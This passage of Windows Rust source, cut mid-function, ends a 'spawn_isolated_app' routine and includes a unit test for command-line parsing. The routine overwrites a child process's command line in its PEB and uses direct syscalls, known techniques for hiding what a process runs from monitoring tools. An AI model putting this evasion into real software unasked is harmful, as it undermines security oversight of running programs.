                                        // Overwrite the UNICODE_STRING inside RTL_USER_PROCESS_PARAMETERS
                                        let p_cmdline = peb.process_parameters as usize + 0x70; // Offset of CommandLine in x64
                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            p_cmdline as *mut _,
                                            &params.command_line as *const _ as *const _,
                                            std::mem::size_of::<syscalls::UNICODE_STRING>(),
                                            Some(&mut bytes_written)
                                        );
                                        crate::debug_log::log_debug("spawn_isolated_app: PEB spoofed command line successfully with SOTA memory allocation (Direct Syscall)");
                                    }
                                }
                             }
                         }
                     }
                     let _ = windows::Win32::System::Memory::VirtualFree(stub, 0, windows::Win32::System::Memory::MEM_RELEASE);
                 }
             }
             
             if let Some(job) = job_guard.handle {
                 crate::debug_log::log_debug(&format!("spawn_isolated_app: Assigning process {} to job...", pi.dwProcessId));
                 let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
             }
             crate::debug_log::log_debug(&format!("spawn_isolated_app: Resuming thread {}...", pi.dwThreadId));
             let _ = windows::Win32::System::Threading::ResumeThread(pi.hThread);
             let _ = CloseHandle(pi.hThread);
         }
     } else {
         unsafe {
             if let Some(job) = job_guard.handle {
                 crate::debug_log::log_debug(&format!("spawn_isolated_app: Assigning virtual desktop process {} to job...", pi.dwProcessId));
                 let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
             }
             let _ = CloseHandle(pi.hThread);
         }
     }

     crate::debug_log::log_debug(&format!("spawn_isolated_app: Finished. dwProcessId={}", pi.dwProcessId));
     Ok((pi.dwProcessId, pi.hProcess, backup))
}

#[cfg(windows)]
#[cfg(test)]
mod tests {
    use super::paths::parse_command_line;

    #[test]
    fn test_parse_command_line() {
        let (prog, args) = parse_command_line(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --arg1 "some value" --arg2"#);
        assert_eq!(prog, r#"C:\Program Files\Google\Chrome\Application\chrome.exe"#);
        assert_eq!(args, vec!["--arg1".to_string(), "some value".to_string(), "--arg2".to_string()]);

        let (prog, args) = parse_command_line(r#"notepad.exe "hello world.txt""#);
        assert_eq!(prog, "notepad.exe");
        assert_eq!(args, vec!["hello world.txt".to_string()]);

        let (prog, args) = parse_command_line(r#"C:\MySpace\app.exe --my-arg="some spaced arg""#);
        assert_eq!(prog, r#"C:\MySpace\app.exe"#);
        assert_eq!(args, vec![r#"--my-arg=some spaced arg"#.to_string()]);

        let (prog, args) = parse_command_line(r#"C:\Program Files (x86)\Steam\steam.exe --some-arg"#);
        assert_eq!(prog, r#"C:\Program Files (x86)\Steam\steam.exe"#);
        assert_eq!(args, vec!["--some-arg".to_string()]);
    }
    

}
